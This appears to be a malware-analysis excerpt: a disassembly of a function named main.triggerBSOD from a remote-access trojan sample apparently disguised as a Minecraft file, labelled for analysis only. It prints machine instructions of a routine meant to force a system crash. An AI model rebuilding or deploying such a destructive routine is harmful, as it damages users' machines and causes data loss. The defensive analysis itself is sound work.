; ============================================================
; FUNCTION: main.triggerBSOD
; PURPOSE:  forces a blue-screen (destructive action)
; SOURCE:   minecraft.DONOTRUN (agent77/DIDY RAT)
; ADDR:     0x14058ff80 - 0x140590000
; NOTE:     disassembly excerpt for ANALYSIS ONLY.
;           this is NOT a runnable program. do not run it.
; ============================================================

Disassembly of section .text:

000000014058ff80 <.text+0x58ef80>:
   14058ff80:	49 3b 66 10          	cmp    0x10(%r14),%rsp
   14058ff84:	76 72                	jbe    0x14058fff8
   14058ff86:	55                   	push   %rbp
   14058ff87:	48 89 e5             	mov    %rsp,%rbp
   14058ff8a:	48 83 ec 20          	sub    $0x20,%rsp
   14058ff8e:	48 8d 05 4b 84 0a 00 	lea    0xa844b(%rip),%rax        # 0x1406383e0
   14058ff95:	e8 86 ea a8 ff       	call   0x14001ea20
   14058ff9a:	48 c7 00 01 00 00 00 	movq   $0x1,(%rax)
   14058ffa1:	44 0f 11 78 08       	movups %xmm15,0x8(%rax)
   14058ffa6:	48 8b 0d 4b 69 61 00 	mov    0x61694b(%rip),%rcx        # 0x140ba68f8
   14058ffad:	48 89 c3             	mov    %rax,%rbx
   14058ffb0:	bf 03 00 00 00       	mov    $0x3,%edi
   14058ffb5:	48 89 c8             	mov    %rcx,%rax
   14058ffb8:	48 89 f9             	mov    %rdi,%rcx
   14058ffbb:	0f 1f 44 00 00       	nopl   0x0(%rax,%rax,1)
   14058ffc0:	e8 bb a0 b2 ff       	call   0x1400ba080
   14058ffc5:	48 8d 05 74 8a 0a 00 	lea    0xa8a74(%rip),%rax        # 0x140638a40
   14058ffcc:	e8 4f ea a8 ff       	call   0x14001ea20
   14058ffd1:	48 c7 00 01 00 00 00 	movq   $0x1,(%rax)
   14058ffd8:	48 8b 0d 29 69 61 00 	mov    0x616929(%rip),%rcx        # 0x140ba6908
   14058ffdf:	48 89 c3             	mov    %rax,%rbx
   14058ffe2:	bf 01 00 00 00       	mov    $0x1,%edi
   14058ffe7:	48 89 c8             	mov    %rcx,%rax
   14058ffea:	48 89 f9             	mov    %rdi,%rcx
   14058ffed:	e8 8e a0 b2 ff       	call   0x1400ba080
   14058fff2:	48 83 c4 20          	add    $0x20,%rsp
   14058fff6:	5d                   	pop    %rbp
   14058fff7:	c3                   	ret
   14058fff8:	e8 a3 54 af ff       	call   0x1400854a0
   14058fffd:	eb 81                	jmp    0x14058ff80
   14058ffff:	cc                   	int3
